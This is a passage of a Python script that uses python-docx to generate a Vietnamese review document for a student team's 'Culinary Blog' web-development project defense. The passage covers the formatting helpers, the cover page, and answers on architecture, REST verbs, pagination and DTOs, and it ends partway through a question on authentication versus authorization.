# -*- coding: utf-8 -*-
"""
Script tạo tài liệu Word hoàn chỉnh: ON_TAP_CAU_HOI_BAO_VE_PTUDWEBNC.docx
Phân tích 100% dựa trên mã nguồn thực tế của dự án Culinary Blog (Nhóm 14)
Định dạng: Times New Roman, cỡ chữ 13pt, căn lề chuẩn, đánh số trang tự động.
"""

import os
import shutil
import docx
from docx import Document
from docx.shared import Pt, Inches, RGBColor, Cm
from docx.enum.text import WD_ALIGN_PARAGRAPH
from docx.enum.table import WD_TABLE_ALIGNMENT, WD_ALIGN_VERTICAL
from docx.oxml import OxmlElement, parse_xml
from docx.oxml.ns import qn, nsdecls

def set_cell_shading(cell, color_hex):
    shading = parse_xml(f'<w:shd {nsdecls("w")} w:fill="{color_hex}"/>')
    cell._tc.get_or_add_tcPr().append(shading)

def set_cell_margins(cell, top=100, bottom=100, left=140, right=140):
    tcPr = cell._tc.get_or_add_tcPr()
    tcMar = OxmlElement('w:tcMar')
    for m, val in [('top', top), ('bottom', bottom), ('left', left), ('right', right)]:
        node = OxmlElement(f'w:{m}')
        node.set(qn('w:w'), str(val))
        node.set(qn('w:type'), 'dxa')
        tcMar.append(node)
    tcPr.append(tcMar)

def add_page_number_to_footer(doc):
    for section in doc.sections:
        footer = section.footer
        p = footer.paragraphs[0] if footer.paragraphs else footer.add_paragraph()
        p.alignment = WD_ALIGN_PARAGRAPH.CENTER
        run_prefix = p.add_run("Tài liệu Ôn tập & Bảo vệ Đồ án PTUDWNC – Nhóm 14 (Culinary Blog)   |   Trang ")
        run_prefix.font.name = "Times New Roman"
        run_prefix.font.size = Pt(10)
        run_prefix.font.italic = True
        run_prefix.font.color.rgb = RGBColor(100, 100, 100)

        fldChar1 = OxmlElement('w:fldChar')
        fldChar1.set(qn('w:fldCharType'), 'begin')
        instrText = OxmlElement('w:instrText')
        instrText.set(qn('xml:space'), 'preserve')
        instrText.text = "PAGE"
        fldChar2 = OxmlElement('w:fldChar')
        fldChar2.set(qn('w:fldCharType'), 'separate')
        fldChar3 = OxmlElement('w:fldChar')
        fldChar3.set(qn('w:fldCharType'), 'end')

        r_page = p.add_run()
        r_page.font.name = "Times New Roman"
        r_page.font.size = Pt(10)
        r_page.font.bold = True
        r_page._r.append(fldChar1)
        r_page._r.append(instrText)
        r_page._r.append(fldChar2)
        r_page._r.append(fldChar3)

def create_document():
    doc = Document()

    # Cấu hình lề trang chuẩn in ấn A4
    for section in doc.sections:
        section.page_width = Cm(21.0)
        section.page_height = Cm(29.7)
        section.top_margin = Cm(2.0)
        section.bottom_margin = Cm(2.0)
        section.left_margin = Cm(2.5)
        section.right_margin = Cm(2.0)

    # Cấu hình font mặc định Times New Roman 13pt
    style_normal = doc.styles['Normal']
    style_normal.font.name = 'Times New Roman'
    style_normal.font.size = Pt(13)
    style_normal.font.color.rgb = RGBColor(20, 20, 20)
    style_normal._element.rPr.rFonts.set(qn('w:eastAsia'), 'Times New Roman')
    style_normal.paragraph_format.line_spacing = 1.25
    style_normal.paragraph_format.space_after = Pt(6)

    add_page_number_to_footer(doc)
    return doc

def add_section_heading(doc, text):
    p = doc.add_paragraph()
    p.paragraph_format.space_before = Pt(16)
    p.paragraph_format.space_after = Pt(8)
    p.paragraph_format.keep_with_next = True
    run = p.add_run(text)
    run.font.name = 'Times New Roman'
    run.font.size = Pt(16)
    run.font.bold = True
    run.font.color.rgb = RGBColor(153, 51, 0)
    # Đường kẻ dưới tiêu đề phần
    pBdr = parse_xml(f'<w:pBdr {nsdecls("w")}><w:bottom w:val="single" w:sz="12" w:space="4" w:color="D97706"/></w:pBdr>')
    p._p.get_or_add_pPr().append(pBdr)
    return p

def add_sub_heading(doc, text):
    p = doc.add_paragraph()
    p.paragraph_format.space_before = Pt(12)
    p.paragraph_format.space_after = Pt(4)
    p.paragraph_format.keep_with_next = True
    run = p.add_run(text)
    run.font.name = 'Times New Roman'
    run.font.size = Pt(14)
    run.font.bold = True
    run.font.color.rgb = RGBColor(30, 58, 138)
    return p

def add_para(doc, text, bold_prefix="", italic=False, align=WD_ALIGN_PARAGRAPH.JUSTIFY, space_after=6):
    p = doc.add_paragraph()
    p.alignment = align
    p.paragraph_format.line_spacing = 1.25
    p.paragraph_format.space_after = Pt(space_after)
    if bold_prefix:
        r_bold = p.add_run(bold_prefix)
        r_bold.font.name = 'Times New Roman'
        r_bold.font.size = Pt(13)
        r_bold.font.bold = True
        r_bold.font.italic = italic
    if text:
        r_txt = p.add_run(text)
        r_txt.font.name = 'Times New Roman'
        r_txt.font.size = Pt(13)
        r_txt.font.italic = italic
    return p

def add_bullet(doc, bold_prefix, text):
    p = doc.add_paragraph()
    p.alignment = WD_ALIGN_PARAGRAPH.JUSTIFY
    p.paragraph_format.left_indent = Cm(0.6)
    p.paragraph_format.line_spacing = 1.25
    p.paragraph_format.space_after = Pt(4)
    r_dot = p.add_run("• ")
    r_dot.font.name = 'Times New Roman'
    r_dot.font.size = Pt(13)
    r_dot.font.bold = True
    if bold_prefix:
        r_b = p.add_run(bold_prefix)
        r_b.font.name = 'Times New Roman'
        r_b.font.size = Pt(13)
        r_b.font.bold = True
    if text:
        r_t = p.add_run(text)
        r_t.font.name = 'Times New Roman'
        r_t.font.size = Pt(13)
    return p

def add_question_block(doc, q_title, answer_items, references):
    # Hộp câu hỏi nền vàng nhạt để nổi bật
    tbl = doc.add_table(rows=1, cols=1)
    tbl.alignment = WD_TABLE_ALIGNMENT.CENTER
    cell = tbl.cell(0, 0)
    set_cell_shading(cell, "FEF3C7")
    set_cell_margins(cell, top=120, bottom=120, left=180, right=180)
    p = cell.paragraphs[0]
    p.alignment = WD_ALIGN_PARAGRAPH.JUSTIFY
    p.paragraph_format.space_after = Pt(0)
    p.paragraph_format.line_spacing = 1.25
    run_q = p.add_run(q_title)
    run_q.font.name = 'Times New Roman'
    run_q.font.size = Pt(13.5)
    run_q.font.bold = True
    run_q.font.color.rgb = RGBColor(146, 64, 14)

    # Dòng "Trả lời:"
    p_ans_lbl = doc.add_paragraph()
    p_ans_lbl.paragraph_format.space_before = Pt(6)
    p_ans_lbl.paragraph_format.space_after = Pt(3)
    p_ans_lbl.paragraph_format.keep_with_next = True
    r_lbl = p_ans_lbl.add_run("Trả lời:")
    r_lbl.font.name = 'Times New Roman'
    r_lbl.font.size = Pt(13)
    r_lbl.font.bold = True
    r_lbl.font.underline = True
    r_lbl.font.color.rgb = RGBColor(20, 83, 45)

    for bold_part, text_part in answer_items:
        add_bullet(doc, bold_part, text_part)

    if references:
        p_ref = doc.add_paragraph()
        p_ref.alignment = WD_ALIGN_PARAGRAPH.LEFT
        p_ref.paragraph_format.left_indent = Cm(0.6)
        p_ref.paragraph_format.space_before = Pt(3)
        p_ref.paragraph_format.space_after = Pt(12)
        for idx, ref in enumerate(references):
            r_ref = p_ref.add_run(ref + ("\n" if idx < len(references) - 1 else ""))
            r_ref.font.name = 'Times New Roman'
            r_ref.font.size = Pt(12)
            r_ref.font.italic = True
            r_ref.font.bold = True
            r_ref.font.color.rgb = RGBColor(30, 64, 175)


def build_cover_and_intro(doc):
    # ==================== 1. TRANG TIÊU ĐỀ ====================
    p_uni = doc.add_paragraph()
    p_uni.alignment = WD_ALIGN_PARAGRAPH.CENTER
    p_uni.paragraph_format.space_before = Pt(24)
    r1 = p_uni.add_run("TRƯỜNG ĐẠI HỌC KHOA HỌC TỰ NHIÊN – ĐHQG-HCM\nKHOA CÔNG NGHỆ THÔNG TIN – BỘ MÔN CÔNG NGHỆ PHẦN MỀM\n❖  ❖  ❖")
    r1.font.name = 'Times New Roman'
    r1.font.size = Pt(14)
    r1.font.bold = True

    p_title = doc.add_paragraph()
    p_title.alignment = WD_ALIGN_PARAGRAPH.CENTER
    p_title.paragraph_format.space_before = Pt(36)
    p_title.paragraph_format.space_after = Pt(18)
    r_title = p_title.add_run("TÀI LIỆU ÔN TẬP VÀ TRẢ LỜI CÂU HỎI\nPHÁT TRIỂN ỨNG DỤNG WEB NÂNG CAO")
    r_title.font.name = 'Times New Roman'
    r_title.font.size = Pt(20)
    r_title.font.bold = True
    r_title.font.color.rgb = RGBColor(153, 51, 0)

    p_sub = doc.add_paragraph()
    p_sub.alignment = WD_ALIGN_PARAGRAPH.CENTER
    p_sub.paragraph_format.space_after = Pt(24)
    r_sub = p_sub.add_run(
        "Đề tài đồ án: Nền tảng Chia sẻ & Khám phá Công thức Ẩm thực Trực tuyến (Culinary Blog)\n"
        "(Phân tích và đối chiếu trực tiếp 100% từ mã nguồn thực tế của Nhóm 14 – Lab 01 đến Lab 08)"
    )
    r_sub.font.name = 'Times New Roman'
    r_sub.font.size = Pt(13.5)
    r_sub.font.italic = True
    r_sub.font.bold = True

    # Bảng danh sách thành viên nhóm
    tbl = doc.add_table(rows=5, cols=4)
    tbl.alignment = WD_TABLE_ALIGNMENT.CENTER
    headers = ["STT", "Họ và tên sinh viên", "MSSV", "Vai trò & Phân hệ phụ trách trong mã nguồn"]
    rows = [
        ["1", "Nguyễn Nhất Minh", "2312690", "Trưởng nhóm, Backend Clean Architecture, Auth & JWT Rotation, Chống BOLA, User Admin"],
        ["2", "Bùi Trung Hiếu", "2312611", "Frontend Lead (Next.js 16), Recipe Wizard 4 bước, Status Lifecycle, Cooking Focus Mode"],
        ["3", "Phan Thanh Huy", "2312634", "DevOps (Docker Compose), EF Core AuditLogInterceptor (JSONB Diff), 71 Automated Tests"],
        ["4", "Nguyễn Thế Khải", "2312640", "Database & PostgreSQL FTS GIN Index, Redis Caching, MinIO S3 Storage, Category Admin"]
    ]
    for c_idx, h in enumerate(headers):
        cell = tbl.cell(0, c_idx)
        set_cell_shading(cell, "1E3A8A")
        set_cell_margins(cell, 100, 100, 120, 120)
        p = cell.paragraphs[0]
        p.alignment = WD_ALIGN_PARAGRAPH.CENTER
        r = p.add_run(h)
        r.font.name = 'Times New Roman'
        r.font.size = Pt(12.5)
        r.font.bold = True
        r.font.color.rgb = RGBColor(255, 255, 255)

    for r_idx, row_data in enumerate(rows, start=1):
        for c_idx, val in enumerate(row_data):
            cell = tbl.cell(r_idx, c_idx)
            set_cell_shading(cell, "F8FAFC" if r_idx % 2 == 1 else "FFFFFF")
            set_cell_margins(cell, 90, 90, 120, 120)
            p = cell.paragraphs[0]
            p.alignment = WD_ALIGN_PARAGRAPH.CENTER if c_idx in (0, 2) else WD_ALIGN_PARAGRAPH.LEFT
            r = p.add_run(val)
            r.font.name = 'Times New Roman'
            r.font.size = Pt(12.5)
            r.font.bold = (c_idx in (0, 1, 2))

    doc.add_page_break()

    # ==================== 2. GIỚI THIỆU NGẮN VỀ DỰ ÁN ====================
    add_section_heading(doc, "I. GIỚI THIỆU TỔNG QUAN VỀ DỰ ÁN CULINARY BLOG")
    add_bullet(doc, "1. Tên dự án: ", "Nền tảng Chia sẻ và Khám phá Công thức Ẩm thực Trực tuyến – Culinary Blog.")
    add_bullet(doc, "2. Mục tiêu dự án: ",
               "Xây dựng một hệ sinh thái web hoàn chỉnh cho cộng đồng yêu ẩm thực Việt Nam, cho phép độc giả tìm kiếm công thức nấu ăn "
               "không dấu/có dấu theo thời gian thực, xem định lượng nguyên liệu động theo khẩu phần, bật chế độ nấu ăn rảnh tay (Cooking Mode), "
               "cho phép đầu bếp (Author) biên soạn công thức đa bước có tải ảnh lên đám mây, và hỗ trợ Quản trị viên (Admin) kiểm soát người dùng, "
               "danh mục cũng như nhật ký kiểm toán hệ thống (Audit Logs).")
    add_bullet(doc, "3. Công nghệ sử dụng thực tế trong mã nguồn: ", "")
    add_para(doc,
             "– Backend: C# / .NET 10 Minimal APIs, Entity Framework Core 10 (Npgsql), MediatR (CQRS & Pipeline Behaviors), FluentValidation, "
             "Mapster, ASP.NET Core Identity, JWT Bearer (HMAC-SHA256), Serilog, Scalar UI (OpenAPI 3.1).\n"
             "– Frontend: Next.js 16.3.5 (App Router), React 19, TypeScript 5, Tailwind CSS v4, shadcn/ui, TanStack Query v5, Zustand v5 (persist), "
             "Auth.js / NextAuth v5 beta, React Hook Form v7 + Zod v4, Axios Client tích hợp Silent Token Refresh Interceptor.\n"
             "– Cơ sở dữ liệu & Hạ tầng: PostgreSQL 16 (tích hợp extension unaccent và chỉ mục GIN trên cột tsvector SearchVector), "
             "Redis 7 (IDistributedCache), MinIO Object Storage (qua AWSSDK.S3 kèm cơ chế Local Storage Fallback tại wwwroot/uploads).\n"
             "– Kiểm thử tự động: xUnit, Testcontainers, Microsoft.AspNetCore.Mvc.Testing, Playwright E2E (tổng cộng 71 bài test Backend: 24 Unit Tests + 47 Integration Tests).",
             align=WD_ALIGN_PARAGRAPH.JUSTIFY)
    add_bullet(doc, "4. Kiến trúc hệ thống & Tổ chức thư mục: ",
               "Dự án được thiết kế theo mô hình Modular Monolith kết hợp Clean Architecture 4 tầng ở Backend (CulinaryBlog.Domain, "
               "CulinaryBlog.Application, CulinaryBlog.Infrastructure, CulinaryBlog.API) và kiến trúc Route Groups ở Frontend "
               "(src/app/(main), src/app/(auth), src/app/(categories), src/app/(dashboard)).")
    add_bullet(doc, "5. Các chức năng chính & Dữ liệu thực tế đã triển khai: ",
               "Đã hoàn thiện hơn 40 API endpoints và 17 trang giao diện: Xác thực JWT & Refresh Token Rotation, Phát hiện đánh cắp token (Token Theft Detection), "
               "Đăng nhập Google OAuth, Quên/Đổi mật khẩu HMAC-SHA256, Quản lý vòng đời công thức (Draft -> Published -> Archived -> Soft Deleted), "
               "Kiểm soát xung đột đồng thời (Optimistic Concurrency với RowVersion), Upload ảnh MinIO kiểm tra Magic Bytes, Quản trị Users (RBAC & Khóa tài khoản), "
               "Quản trị Categories, Xem Audit Logs JSONB Diff, Chế độ nấu ăn Cooking Focus Mode. Hệ thống đã được nạp sẵn 12 Chuyên mục và 55 Công thức món ăn Việt Nam thực tế.")


def build_part1_q1_to_q10(doc):
    add_section_heading(doc, "II. PHẦN I – TRẢ LỜI CÂU HỎI LÝ THUYẾT (CÂU 1 – CÂU 20)")

    # CÂU 1
    add_question_block(
        doc,
        "Câu 1: Phân tích ưu và nhược điểm của Monolithic Architecture. Trong trường hợp nào bạn vẫn nên chọn Monolithic cho một dự án mới?",
        [
            ("Khái niệm & Bản chất: ",
             "Monolithic Architecture (Kiến trúc nguyên khối) là mô hình trong đó toàn bộ các thành phần nghiệp vụ của ứng dụng "
             "(như xác thực, quản lý công thức, danh mục, người dùng, upload ảnh, nhật ký hệ thống) được đóng gói và triển khai trong một tiến trình (process) thực thi duy nhất."),
            ("Ưu điểm của Monolithic Architecture: ",
             "(1) Đơn giản trong phát triển và triển khai: Chỉ cần build và chạy một project thực thi duy nhất, dễ cấu hình Docker Compose và CI/CD. "
             "(2) Hiệu năng giao tiếp nội bộ cao: Các module gọi nhau trực tiếp qua lời gọi hàm trong bộ nhớ (in-memory method calls) thay vì gọi qua mạng (RPC/HTTP) như Microservices, không bị độ trễ mạng. "
             "(3) Dễ dàng đảm bảo tính toàn vẹn giao tác (ACID Transaction): Vì dùng chung một cơ sở dữ liệu PostgreSQL và một DbContext, việc commit đồng thời nhiều bảng (ví dụ lưu Recipe kèm AuditLog) diễn ra gọn trong một lệnh SaveChangesAsync(). "
             "(4) Dễ debug và kiểm thử tích hợp end-to-end."),
            ("Nhược điểm của Monolithic Architecture: ",
             "(1) Khi quy mô mã nguồn phình quá lớn, nếu không phân tách tầng tốt sẽ dễ rơi vào tình trạng 'Big Ball of Mud' (phụ thuộc chồng chéo). "
             "(2) Khó mở rộng độc lập từng thành phần (ví dụ chỉ muốn scale riêng module tìm kiếm mà vẫn phải nhân bản cả khối ứng dụng). "
             "(3) Bị gắn chặt vào một nền tảng công nghệ duy nhất (.NET 10) và mỗi lần cập nhật một tính năng nhỏ đều phải build/deploy lại toàn bộ khối Backend."),
            ("Khi nào nên chọn Monolithic cho một dự án mới? ",
             "Khi bắt đầu một dự án mới (startup, sản phẩm MVP hoặc đồ án quy mô nhóm nhỏ từ 3–8 thành viên), khi ranh giới nghiệp vụ (domain boundaries) đang cần hoàn thiện nhanh, "
             "và chưa có nhu cầu chịu tải hàng triệu request/giây độc lập trên từng dịch vụ. Cách tốt nhất cho dự án mới là chọn 'Modular Monolith kết hợp Clean Architecture' – giữ sự đơn giản khi vận hành của Monolith nhưng tách biệt rõ các tầng để dễ tách thành Microservices về sau nếu cần."),
            ("Liên hệ thực tế trong dự án Culinary Blog: ",
             "Nhóm em xây dựng Backend dưới dạng một khối Monolith chuẩn Clean Architecture gồm 4 project trong cùng một Solution (CulinaryBlog.slnx): "
             "Domain, Application, Infrastructure và API, kết nối chung vào một CSDL PostgreSQL. Nhờ kiến trúc này, nhóm chỉ cần một tiến trình CulinaryBlog.API "
             "chạy ở cổng 5075 là phục vụ toàn bộ 40+ endpoints từ Auth, Recipes, Categories, Users cho đến Media và AuditLogs, đồng thời dễ dàng chạy 47 bài Integration Tests thông qua WebApplicationFactory.")
        ],
        [
            "[Tham chiếu: culinary-blog/src/backend/CulinaryBlog.slnx – Cấu trúc Solution 4 tầng Clean Architecture]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.API/Program.cs – Điểm khởi chạy tập trung toàn bộ dịch vụ và endpoints]"
        ]
    )

    # CÂU 2
    add_question_block(
        doc,
        "Câu 2: Giải thích Dependency Rule trong Clean Architecture. Tại sao Application Layer không được import trực tiếp từ Infrastructure Layer? Điều gì xảy ra nếu vi phạm quy tắc này?",
        [
            ("Giải thích Dependency Rule (Quy tắc phụ thuộc): ",
             "Trong Clean Architecture, các vòng tròn kiến trúc đi từ trong ra ngoài: Domain (trong cùng) -> Application -> Infrastructure / API (ngoài cùng). "
             "Dependency Rule quy định rằng: Mọi sự phụ thuộc mã nguồn (source code dependencies) chỉ được phép hướng vào bên trong. Tầng bên trong tuyệt đối không được biết hay khai báo tham chiếu (project reference / using) tới bất kỳ class nào ở tầng bên ngoài."),
            ("Tại sao Application Layer không được import trực tiếp từ Infrastructure Layer? ",
             "Vì Application Layer chứa các quy tắc nghiệp vụ ứng dụng (Use Cases / CQRS Command & Query Handlers), còn Infrastructure Layer chứa các chi tiết kỹ thuật hạ tầng dễ thay đổi "
             "(như EF Core PostgreSQL, Redis, MinIO S3, JWT). Để Application sử dụng được dịch vụ của Infrastructure mà không vi phạm Dependency Rule, chúng ta áp dụng nguyên lý Đảo ngược phụ thuộc (Dependency Inversion Principle - DIP): "
             "Tầng Application định nghĩa các Interface (hợp đồng trừu tượng), còn tầng Infrastructure sẽ phụ thuộc vào Application để viết class thực thi (Implementation) các Interface đó."),
            ("Điều gì xảy ra nếu vi phạm quy tắc này? ",
             "(1) Xảy ra lỗi phụ thuộc vòng tròn (Circular Dependency) không thể biên dịch nếu cả hai tầng cùng tham chiếu lẫn nhau. "
             "(2) Logic nghiệp vụ bị trói chặt (tightly coupled) vào công nghệ cụ thể: Ví dụ nếu Handler gọi trực tiếp AmazonS3Client hoặc NpgsqlConnection, khi đổi từ MinIO sang Azure Blob hoặc đổi DB, ta phải sửa lại toàn bộ code nghiệp vụ. "
             "(3) Rất khó viết Unit Test độc lập cho các Handler vì không thể dễ dàng mock các dịch vụ hạ tầng."),
            ("Liên hệ thực tế trong dự án Culinary Blog: ",
             "Trong file CulinaryBlog.Application.csproj, project này CHỈ tham chiếu duy nhất tới CulinaryBlog.Domain.csproj. "
             "Tại thư mục Application/Common/Interfaces, nhóm định nghĩa các interface như IApplicationDbContext, IUnitOfWork, IRecipeRepository, IJwtService, IFileStorageService, ICacheService. "
             "Ngược lại, project CulinaryBlog.Infrastructure tham chiếu tới Application để cài đặt các class cụ thể như CulinaryBlogDbContext, RecipeRepository, JwtService, MinioStorageService, RedisCacheService và đăng ký DI tại Program.cs.")
        ],
        [
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.Application/CulinaryBlog.Application.csproj – Chỉ chứa ProjectReference tới CulinaryBlog.Domain]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.Application/Common/Interfaces/IFileStorageService.cs & IJwtService.cs – Các interface trừu tượng ở tầng Application]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.Infrastructure/Storage/MinioStorageService.cs – Class hạ tầng thực thi IFileStorageService]"
        ]
    )

    # CÂU 3
    add_question_block(
        doc,
        "Câu 3: Trong RESTful API design, khi nào nên dùng PUT và khi nào nên dùng PATCH? Hãy đưa ra ví dụ cụ thể trong context của Culinary Blog.",
        [
            ("Phân biệt PUT và PATCH trong thiết kế RESTful API: ",
             "– PUT dùng khi cập nhật toàn bộ (Full Replacement/Update) một tài nguyên: Client gửi lên đầy đủ các trường thông tin đại diện cho trạng thái mới của tài nguyên đó. PUT có tính lũy đẳng (idempotent – gọi nhiều lần với cùng payload đều cho ra cùng một trạng thái). "
             "– PATCH dùng khi cập nhật một phần (Partial Update) hoặc thay đổi một thuộc tính/trạng thái cụ thể của tài nguyên mà không cần gửi lại toàn bộ đối tượng."),
            ("Ví dụ cụ thể dùng PUT trong dự án Culinary Blog: ",
             "(1) Cập nhật toàn bộ thông tin công thức nấu ăn: Endpoint PUT /api/v1/recipes/{id:guid} nhận vào UpdateRecipeCommand chứa đầy đủ Title, Slug, Description, Instructions, PrepTime, CookTime, Servings, Difficulty, CategoryId, Nutrition và RowVersion. "
             "(2) Cập nhật toàn bộ thông tin một danh mục: Endpoint PUT /api/v1/categories/{id:guid} nhận đầy đủ Name, Slug, Description, ImageUrl, OrderIndex. "
             "(3) Cập nhật hồ sơ cá nhân: Endpoint PUT /api/v1/users/me nhận DisplayName, Bio, AvatarUrl."),
            ("Ví dụ cụ thể dùng PATCH trong dự án Culinary Blog: ",
             "Trong file RecipeImagesEndpoints.cs, khi người dùng chỉ muốn đánh dấu một bức ảnh có sẵn thành ảnh bìa chính (IsPrimary = true) mà không sửa file ảnh hay các thông tin khác của công thức, nhóm sử dụng đúng phương thức PATCH: "
             "PATCH /api/v1/recipes/{id:guid}/images/{imageId:guid}/primary (gọi hàm SetPrimaryImage gửi SetPrimaryRecipeImageCommand)."),
            ("Kết luận ghi nhớ: ",
             "Thay thế/cập nhật toàn bộ form thông tin của thực thể thì dùng PUT; chỉ chỉnh sửa một trường hoặc bật một cờ trạng thái nhỏ (như đặt ảnh chính) thì dùng PATCH.")
        ],
        [
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.API/Endpoints/RecipeEndpoints.cs – group.MapPut(\"/{id:guid}\", ...) cập nhật toàn bộ Recipe]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.API/Endpoints/RecipeImagesEndpoints.cs – group.MapPatch(\"/{imageId:guid}/primary\", SetPrimaryImage) đặt ảnh bìa chính]"
        ]
    )

    # CÂU 4
    add_question_block(
        doc,
        "Câu 4: Cursor-based pagination có ưu điểm gì so với Offset-based pagination? Ứng dụng Culinary Blog của bạn đã sử dụng kỹ thuật nào? Giải thích lý do lựa chọn giải pháp đó.",
        [
            ("So sánh Cursor-based pagination và Offset-based pagination: ",
             "– Offset-based pagination sử dụng cặp tham số (page, pageSize) tương ứng với câu lệnh SQL OFFSET ((page - 1) * pageSize) LIMIT pageSize (trong EF Core là .Skip().Take()). Nhược điểm của Offset là khi dữ liệu lên tới hàng triệu bản ghi và người dùng nhảy tới trang rất sâu (ví dụ page 10.000), DB vẫn phải quét qua toàn bộ các dòng phía trước để bỏ qua, gây chậm; đồng thời có thể bị lệch hoặc lặp dòng nếu có bản ghi mới chèn vào giữa lúc chuyển trang. "
             "– Cursor-based pagination sử dụng một con trỏ mốc (ví dụ WHERE CreatedAt < @lastCreatedAt AND Id < @lastId LIMIT @pageSize). Ưu điểm của Cursor là tốc độ truy vấn luôn ổn định O(1) nhờ đánh thẳng vào B-Tree Index dù cuộn sâu đến đâu, và không bao giờ bị trùng/nhảy dòng khi có dữ liệu mới thêm vào."),
            ("Ứng dụng Culinary Blog của nhóm đã sử dụng kỹ thuật nào? ",
             "Dự án Culinary Blog hiện tại đang sử dụng kỹ thuật Offset-based pagination trên toàn bộ các API danh sách (Recipes, Search, Users, Authors, AuditLogs). "
             "Cụ thể, trong RecipeRepository.GetPagedAsync(), nhóm sử dụng .Skip((page - 1) * pageSize).Take(pageSize) kết hợp với CountAsync() và đóng gói kết quả trả về trong lớp PaginatedResult<T> (hoặc PagedResult<T>) gồm: Items, TotalCount, PageNumber, PageSize, TotalPages, HasPreviousPage, HasNextPage."),
            ("Lý do nhóm lựa chọn Offset-based pagination cho Culinary Blog: ",
             "(1) Yêu cầu giao diện người dùng (UI/UX): Các trang Khám phá công thức (/recipes), Trang chủ (/), Quản trị người dùng (/dashboard/users) và Nhật ký hệ thống (/dashboard/logs) đều cần hiển thị thanh phân trang đánh số cụ thể (Trang 1, 2, 3... trên tổng số trang) và cho phép người dùng/Admin nhảy trực tiếp tới một trang bất kỳ – điều mà Cursor-based pagination không hỗ trợ được. "
             "(2) Phù hợp với Full-Text Search có sắp xếp theo điểm độ khớp (ts_rank): Khi tìm kiếm bằng từ khóa, kết quả được sắp xếp động theo điểm Rank(tsQuery), việc dùng Skip/Take đơn giản và chính xác hơn nhiều so với tạo con trỏ phức hợp. "
             "(3) Nhóm đã kiểm soát hiệu năng của Offset bằng cách giới hạn chặt chẽ pageSize tối đa là 100 (trong ValidatePagination) và đánh Index trên các cột sắp xếp (CreatedAt, OccurredAtUtc).")
        ],
        [
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.Infrastructure/Persistence/Repositories/RecipeRepository.cs – Phương thức GetPagedAsync() dùng .Skip((page - 1) * pageSize).Take(pageSize)]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.Application/Common/Models/PaginatedResult.cs & PagedResult.cs – Model đóng gói dữ liệu phân trang]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.API/Endpoints/RecipeEndpoints.cs – Phương thức ValidatePagination() kiểm tra page >= 1 và pageSize từ 1 đến 100]"
        ]
    )

    # CÂU 5
    add_question_block(
        doc,
        "Câu 5: Giải thích tại sao DTO (Data Transfer Object) quan trọng trong Clean Architecture. Điều gì xảy ra nếu bạn trả về Entity trực tiếp từ API endpoint?",
        [
            ("Tại sao DTO quan trọng trong Clean Architecture? ",
             "DTO (Data Transfer Object) là các đối tượng chỉ dùng để vận chuyển dữ liệu qua ranh giới giữa tầng Application/API và Client. DTO giúp tách biệt hoàn toàn mô hình dữ liệu lưu trữ trong Database (Domain Entities) khỏi hợp đồng giao tiếp API bên ngoài (API Contract)."),
            ("4 hậu quả nghiêm trọng nếu trả về Domain Entity trực tiếp từ API endpoint: ",
             "(1) Lộ thông tin nhạy cảm & cấu trúc nội bộ (Security Leak / Over-posting): Ví dụ thực thể ApplicationUser chứa PasswordHash, SecurityStamp, ConcurrencyStamp; hay thực thể Recipe chứa cột SearchVector (kiểu NpgsqlTsVector của riêng PostgreSQL), IsDeleted, DeletedAt. Nếu trả thẳng Entity ra JSON, các thông tin nhạy cảm này sẽ bị phơi bày ra ngoài. "
             "(2) Lỗi vòng lặp tham chiếu vô tận khi Serialize JSON (Circular Reference Exception): Trong Domain của nhóm, Recipe có thuộc tính Category, mà Category lại có danh sách Recipes (ICollection<Recipe>); tương tự Recipe có Steps, và mỗi RecipeStep lại có navigation property trỏ ngược về Recipe. Khi System.Text.Json serialize trực tiếp Entity sẽ bị đệ quy vô tận và văng lỗi 500. "
             "(3) Vấn đề hiệu năng & Over-fetching: Trả thẳng Entity ở API danh sách sẽ kéo theo các trường văn bản rất nặng như Instructions hoặc toàn bộ danh sách con không cần thiết, làm tăng băng thông mạng. "
             "(4) Phá vỡ API Contract khi sửa Database: Bất kỳ khi nào đổi tên một cột trong Entity cũng sẽ làm gãy toàn bộ code Frontend đang gọi API."),
            ("Liên hệ thực tế trong dự án Culinary Blog: ",
             "Nhóm em tuyệt đối không trả Entity trực tiếp ở bất kỳ endpoint nào, mà tách riêng các DTO theo đúng mục đích: "
             "Khi hiển thị danh sách thẻ món ăn, nhóm dùng RecipeSummaryDto (chỉ lấy ảnh bìa CoverImageUrl, tên danh mục CategoryName, tên tác giả AuthorName, thời gian nấu). "
             "Khi vào trang chi tiết món ăn, nhóm dùng RecipeDetailDto (bao gồm danh sách RecipeStepDto, RecipeIngredientDto, RecipeImageDto, RecipeNutritionDto). "
             "Đặc biệt, nhóm còn cài đặt RecipeMappingConfig.ProjectToSummary() để EF Core chỉ SELECT đúng các cột cần thiết ngay từ câu lệnh SQL.")
        ],
        [
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.Application/DTOs/RecipeDtos.cs – Định nghĩa RecipeSummaryDto, RecipeDetailDto, RecipeNutritionDto]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.Application/Common/Mappings/RecipeMappingConfig.cs – Phương thức ProjectToSummary() tối ưu hóa câu lệnh SELECT]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.API/Endpoints/RecipeEndpoints.cs – Các hàm MapToSummaryDto() và MapToDetailDto()]"
        ]
    )

    # CÂU 6
    add_question_block(
        doc,
        "Câu 6: Phân biệt Authentication và Authorization. Cho ví dụ: Trong Culinary Blog, hành động nào chỉ cần Authentication và hành động nào cần cả Authorization?",
        [
            ("Phân biệt Authentication và Authorization: ",
             "– Authentication (Xác thực danh tính - 'Bạn là ai?'): Là quá trình hệ thống kiểm tra thông tin đăng nhập (Email/Password, Google ID Token hoặc JWT Bearer Token) để xác nhận danh tính của người dùng. Nếu thất bại, API trả về mã lỗi HTTP 401 Unauthorized. "
